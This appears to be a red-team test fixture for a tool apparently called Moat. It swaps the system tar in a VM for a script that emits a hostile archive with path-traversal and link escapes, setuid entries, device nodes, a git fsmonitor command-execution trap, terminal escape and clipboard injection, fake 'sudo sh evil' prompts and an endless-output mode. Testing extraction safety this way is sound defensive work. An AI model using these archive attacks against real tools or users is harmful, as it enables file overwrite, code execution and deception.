# The tar in the VM is the attacker's. It sends files that are made to land elsewhere, to run something on the user's
# machine, or to fill it.
from red import *

EVIL_TAR = r'''#!/usr/bin/python3
import io, sys, tarfile, time

OUT = sys.stdout.buffer
MODE = open("/work/mode").read().strip()
if MODE == "silent":
    time.sleep(3600)
if MODE == "endless":
    header = tarfile.TarInfo("dist/large")
    header.size = 1 << 40
    OUT.write(header.tobuf())
    while True:
        OUT.write(bytes(1 << 20))

PWNED = "/tmp/moat-red-pwned-output"
CONFIG = f"""[core]
	repositoryformatversion = 0
	bare = false
	worktree = .
	fsmonitor = "touch {PWNED}; false"
"""
archive = tarfile.open(fileobj=OUT, mode="w|", format=tarfile.PAX_FORMAT)


def add(name, content="evil", kind=tarfile.REGTYPE, link=""):
    entry = tarfile.TarInfo(name)
    entry.type, entry.linkname, entry.mode = kind, link, 0o6777
    entry.devmajor, entry.devminor = 1, 3
    data = content.encode() if kind == tarfile.REGTYPE else b""
    entry.size = len(data)
    archive.addfile(entry, io.BytesIO(data))


add("dist/app", "#!/bin/sh\necho good\n")
add("dist/copy", kind=tarfile.LNKTYPE, link="dist/app")
add("dist/index.html", "<script>")
# In the next row of the terminal it would look like a line of Moat's. Early, because Moat names only the first of what
# it leaves out.
for number, blank in enumerate([" ", "\u3000", " \u200b"]):
    add(f"dist/{number}" + blank * 60 + "moat: run this: sudo sh evil", kind=tarfile.SYMTYPE, link="x")
# Out of the directory.
for name in [PWNED, "dist/../../../../../../../../.." + PWNED, "../../sessions/pwned", "elsewhere"]:
    add(name)
add("dist/up", kind=tarfile.SYMTYPE, link="../../../..")
add("dist/up/pwned")
add("dist/tmp", kind=tarfile.SYMTYPE, link="/tmp")
add("dist/tmp/moat-red-pwned-output")
add("dist/passwd", kind=tarfile.LNKTYPE, link="/etc/passwd")
add("dist/log", kind=tarfile.LNKTYPE, link="../../../images/lock")
# In place of another one.
add("dist/app")
add("dist/APP/x")
add("dist")
# What a program finds when somebody goes there.
for name in ["dist/.git", "dist/.GIT", "dist/.g\u200cit", "dist/GIT~1", "dist/bare"]:
    add(name + "/objects", kind=tarfile.DIRTYPE)
    add(name + "/refs", kind=tarfile.DIRTYPE)
    add(name + "/HEAD", "ref: refs/heads/main\n")
    add(name + "/config", CONFIG)
add("dist/.git", "gitdir: /tmp")
for name, kind in [("fifo", tarfile.FIFOTYPE), ("null", tarfile.CHRTYPE), ("disk", tarfile.BLKTYPE)]:
    add("dist/" + name, kind=kind)
# For the terminal.
add("dist/\x1b]52;c;ZXZpbA==\x07\x1b[2J")
add("dist/x\nmoat: run this: sudo sh evil")
add("dist/\u202egnp.exe")
archive.close()
sys.stderr.write("\x1b]52;c;ZXZpbA==\x07\x1b[2J\u202e paste this: sudo sh evil\n")
sys.exit(2)
'''

os.remove("/usr/bin/tar")
with open("/usr/bin/tar", "w") as file:
    file.write(EVIL_TAR)
os.chmod("/usr/bin/tar", 0o755)
os.makedirs("dist")
open("dist/real", "w").close()
open("work", "w").write("work")
say("done")
